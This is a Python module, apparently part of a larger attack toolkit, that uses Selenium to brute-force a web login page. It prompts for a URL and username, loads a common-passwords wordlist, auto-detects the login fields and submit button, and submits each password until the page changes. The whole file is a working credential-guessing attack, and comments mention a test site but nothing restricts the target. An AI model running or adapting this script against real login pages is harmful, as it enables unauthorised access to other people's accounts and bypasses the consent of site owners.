# modules/brute_forcer.py

from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
import time

def find_input(driver, keywords, fallback_ids=[]):
    """Find an input field using attribute keywords or known fallbacks."""
    inputs = driver.find_elements(By.TAG_NAME, "input")
    for field in inputs:
        for attr in ['id', 'name', 'placeholder']:
            val = field.get_attribute(attr)
            if val and any(k in val.lower() for k in keywords):
                return field

    # Try fallback IDs
    for fid in fallback_ids:
        try:
            return driver.find_element(By.ID, fid)
        except:
            continue
    return None

def find_submit_button(driver):
    """Find submit button using multiple fallback strategies."""
    # Try known ID first (for this test site)
    try:
        return driver.find_element(By.ID, "submit")
    except:
        pass

    # Try common fallbacks
    xpaths = [
        "//button[@type='submit']",
        "//input[@type='submit']",
        "//button[contains(text(), 'Login')]",
        "//input[@value='Login']",
        "//button",
        "//input[@type='button']"
    ]
    for xpath in xpaths:
        try:
            button = driver.find_element(By.XPATH, xpath)
            if button.is_displayed() and button.is_enabled():
                return button
        except:
            continue
    return None

def run():
    url = input("Enter login URL: ").strip()
    username_input = input("Enter username: ").strip()
    wordlist = "wordlists/common_passwords.txt"

    try:
        with open(wordlist, 'r') as file:
            passwords = file.read().splitlines()
    except FileNotFoundError:
        print("[!] Wordlist not found.")
        return

    service = Service()
    driver = webdriver.Chrome(service=service)

    for password in passwords:
        try:
            driver.get(url)
            time.sleep(2)

            # Try auto-detection
            username_field = find_input(driver, ["user", "login"], fallback_ids=["username"])
            password_field = find_input(driver, ["pass", "password"], fallback_ids=["password"])
            submit_button = find_submit_button(driver)

            # Final fallback (hard-coded for the current test site)
            if not username_field:
                try:
                    username_field = driver.find_element(By.ID, "username")
                except:
                    pass
            if not password_field:
                try:
                    password_field = driver.find_element(By.ID, "password")
                except:
                    pass
            if not submit_button:
                try:
                    submit_button = driver.find_element(By.ID, "submit")
                except:
                    pass

            if not username_field or not password_field or not submit_button:
                print("[!] Could not detect all required form elements.")
                break

            username_field.clear()
            username_field.send_keys(username_input)

            password_field.clear()
            password_field.send_keys(password)

            submit_button.click()
            time.sleep(2)

            if driver.current_url != url and "invalid" not in driver.page_source.lower():
                print(f"[+] Password found: {password}")
                driver.quit()
                return
            else:
                print(f"[-] Tried password: {password} — Failed")
        except Exception as e:
            print(f"[!] Error trying password '{password}': {e}")

    driver.quit()
    print("[-] Password not found.")
